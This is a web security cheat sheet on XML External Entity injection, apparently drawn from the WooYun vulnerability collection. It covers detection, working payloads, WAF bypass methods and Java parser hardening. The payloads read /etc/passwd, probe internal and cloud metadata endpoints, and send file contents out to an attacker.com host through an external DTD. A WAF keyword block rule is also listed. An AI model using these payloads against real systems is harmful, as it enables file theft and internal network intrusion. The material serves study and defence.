# Web Security – XXE (XML External Entity Injection)

> Source: WooYun Vulnerability Database | Extracted from web-injection.md

## IV. XXE (XML External Entity Injection)

### 4.1 Nature of the Vulnerability

```
XMLimport-> Parser enables DTD/external entities → Entity references are resolved and executed → File reading/SSRF/RCE
```

**Core formula**: XXE = XML parser allowing external entity references + user-controllable XML input

### 4.2 Detection Methods

**Identification of high-risk entry points**

| Entry Type | Detection Features | Typical Scenario |
|----------|----------|----------|
| API interface | Content-Type contains `text/xml` or `application/xml` | RESTful API, SOAP web services |
| File uploads | SVG images, DOCX/XLSX/PPTX files (essentially ZIP files containing XML) | Profile picture uploads, document imports |
| Data Analysis | XML configuration import, RSS/Atom subscriptions | Backend management, aggregation features |
| Protocol Interactions | SAML authentication, WebDAV, XMPP | SSO login, file management |

**Rapid Detection Process**

```
1. Identify the XML processing interface → Modify the Content-Type to application/xml and test.
2. Send the basic DTD declaration → Observe whether parsing occurs (and note any error differences).
3. Attempt external entity reference → read a known file using the file protocol
4. In the absence of an echo response → OOB out-of-band communication (DNS/HTTP reconnection)
```

### 4.3 Classic Payload

#### File Reading (with echo)

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<foo>&xxe;</foo>
```

#### SSRF Internal Network Discovery

```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://internal:8080/">]>
<foo>&xxe;</foo>

<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>
<foo>&xxe;</foo>
```

#### Blind Injection – OOB External Data

```xml
<!-- External DTD (the attacker's server hosts evil.dtd) -->
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://attacker.com/evil.dtd"> %xxe;]>

<!-- evil.dtdcontent: -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://attacker.com/?d=%file;'>">
%eval;
%exfil;
```

#### Error Message Display

```xml
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % error "<!ENTITY &#x25; e SYSTEM 'file:///nonexistent/%file;'>">
  %error;
  %e;
]>
```

### 4.4 Bypass Techniques

| Bypass Method | Approach | Applicable Scenarios |
|----------|------|----------|
| Encoding bypass | UTF-16BE/LE and UTF-7 encoded XML | WAF based on ASCII pattern matching |
| Parameter entity nesting | `%entity;` replaces `&entity;` | Filter the generic entity `&` |
| XInclude | `<xi:include href="file:///etc/passwd"/>` | The DOCTYPE declaration cannot be controlled |
| SVG embedding | XXE entities embedded in SVG files | Image uploads only |
| Embed DOCX/XLSX files | Modify `[Content_Types].xml` within Office documents | Document upload functionality |
| CDATA wrapping | Use CDATA sections to bypass special-character restrictions | Reading files containing XML special characters |

### 4.5 Defensive Measures

```java
// Java: Disable DTDs and external entities
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
dbf.setFeature("http://xml.org/sax/features/external-general-entities", false);
dbf.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
```

- Disable DTD processing and external entity resolution (preferred)
- Use JSON instead of XML for data exchange.
- Implement whitelist validation and upgrade the XML parsing library.
- WAF rule blocks the keywords `<!DOCTYPE`/`<!ENTITY`/`SYSTEM`

---

